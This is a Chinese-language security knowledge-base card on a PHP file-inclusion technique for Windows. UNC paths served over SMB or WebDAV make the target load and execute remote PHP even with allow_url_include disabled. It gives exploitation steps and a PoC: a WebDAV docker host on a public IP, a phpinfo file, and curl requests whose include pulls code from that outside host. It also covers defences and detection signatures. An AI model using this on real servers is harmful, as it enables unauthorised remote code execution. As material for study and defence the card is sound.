---
id: web-php-file-inclusion-unc-smb-webdav-rfi
title: Windows 下 allow_url_include=off 的 RFI：UNC 路径 //host/share/1.php 经 SMB 或 WebDAV 远程加载 PHP
type: scenario
domain: web
path: web/php/file-inclusion
technique: windows-unc-smb-webdav-remote-file-include
tags:
- php
- lfi
- rfi
- file-inclusion
- unc
- smb
- webdav
- windows
- allow-url-include
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1303
  verified_at: '2026-12-15T12:08:16+08:00'
  notes: 已对照原文与全部 39 张图（图文一致）核对：原理、触发条件、PoC 与原文一致；原文未给组件/版本区间，无 CVE。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-unc-smb-webdav-rfi/
draft: false
kb_aliases:
- UNC 路径 文件包含
- SMB 远程文件包含
- WebDAV 远程文件包含
- allow_url_include 关闭 RFI
- //host/share/1.php
- UNC RFI
---

## 一句话结论

Windows 目标的 PHP 文件包含点即使 `allow_url_include=off`（甚至 `allow_url_fopen=off`），`include` 仍会把 `//host/share/1.php` 这类 UNC 路径当本地文件打开，由 Windows 网络重定向器经 SMB（445）或 WebDAV（80）从远程拉取并执行其中的 PHP 代码——即用 UNC 路径绕过 allow_url_include 实现远程文件包含 getshell；445 被云厂商/安全组封堵时改用 WebDAV 的 80 端口即可。

## 原理

- `allow_url_include` 只约束 PHP 的 URL 流包装器（`http://`、`https://`、`ftp://` 等）；UNC 路径（`\\server\share\file` 或 `//server/share/file`）是**文件系统路径**，include 走普通文件打开，Windows 的文件系统重定向器会把该路径解析成发往远程 host 的 SMB 请求。
- Linux 没有 UNC 路径概念，所以该手法只在 Windows 目标成立（原文明确：SMB 共享需 UNC 路径访问，Linux 无 UNC）。
- 两种承载：SMB 共享（445 出站，需可开 445）或 WebDAV（走 HTTP 80，Windows 的 WebClient 服务会把 `//host/...` 形式路径当 WebDAV 访问）。
- 原文实测：在阿里云 VPS 上装 samba，`lsof -i:445` 确认 smbd 监听，但 `nmap` 显示 `445/tcp filtered`（云上 445 被封）；改用 bytemark/webdav 容器（80 端口）后 `?file=//47.101.46.179//webdav/1.php` 成功包含远程 1.php 并执行（截图回显 phpinfo 页面）。

## 触发条件

- 目标为 Windows 主机；PHP 的 include 参数可控，输入未过滤 `//` / `\\` 前缀，且无 open_basedir/白名单目录阻断。
- 目标能出站访问攻击者的 445（SMB）或 80（WebDAV）；WebDAV 方式不需要 445。
- 远程文件内容会被 include 当 PHP 解析（文件里直接写 `<?php ... ?>`），`allow_url_include` 无论 on/off 均不影响。

## 利用步骤

1. 选择承载：445 可达就起 samba 共享（smb.conf 配 guest ok 的只读共享）；被封 445 就用 WebDAV。
2. WebDAV 承载：`docker run -v /root/webdav:/var/lib/dav -e ANONYMOUS_METHODS=GET,OPTIONS,PROPFIND -e LOCATION=/webdav -p 80:80 --rm --name webdav bytemark/webdav`，把 `1.php`（`<?php phpinfo();?>`）放进 `/root/webdav/data/`。
3. 请求 `http://target/test.php?file=//47.101.46.179//webdav/1.php`（WebDAV）或 `?file=//47.101.46.179/1.php`（SMB 共享）。
4. 页面回显 phpinfo/命令输出即远程 RCE 成功。

## PoC

```bash
# WebDAV 承载（80 端口，避开 445 封锁）
docker run -v /root/webdav:/var/lib/dav \
  -e ANONYMOUS_METHODS=GET,OPTIONS,PROPFIND -e LOCATION=/webdav \
  -p 80:80 --rm --name webdav bytemark/webdav
echo '<?php phpinfo();?>' > /root/webdav/data/1.php

# 目标 include：UNC 路径指向 WebDAV
curl 'http://target/test.php?file=//47.101.46.179//webdav/1.php'
```

```ini
# SMB 承载（需 445 可达）smb.conf 片段
[ethan]
path = /var/www/html/pub
writable = no
guest ok = yes
read only = yes
```

```text
# SMB 变体的 include 参数
http://target/test.php?file=//47.101.46.179/1.php
```

## 变体与关联

- allow_url_include=On 的直接 HTTP RFI：[[web-php-file-inclusion-rfi-http-include-rce]]；`php://input` / `data://` 包装器见 file-inclusion 的其它卡。
- 其它 UNC 包含/UNC 触发：[[web-php-file-inclusion-phpmailer-cve-2021-34551-setlanguage-unc]]（PHPMailer lang_path UNC 包含）；[[web-php-file-inclusion-mail-masta-cve-2016-10956-lfi]] 的变体提到 UNC 思路。
- 变体：`\\host\share\1.php` 反斜杠写法等价；WebDAV 服务也可用 nginx dav 模块等实现；Windows 需 WebClient 服务启动才走 WebDAV。
- 边界：Linux 目标不成立；出站 445/80 被封、输入过滤 `//`/`\\`、open_basedir 或白名单目录限制会阻断。

## 检测与防御

- 输入校验拒绝 `//` 与 `\\` 开头的包含路径；用 realpath + 白名单目录限定 include 路径；开启 open_basedir。
- 限制服务器出站（禁 445/135-139 等 SMB 端口，必要时限制出站 80）；Windows 上非必要时停用 WebClient 服务。
- 检测：Web 访问日志出现 `file=//` 开头的参数；服务器向外的 SMB/WebDAV 连接；php 进程异常打开 UNC 路径。
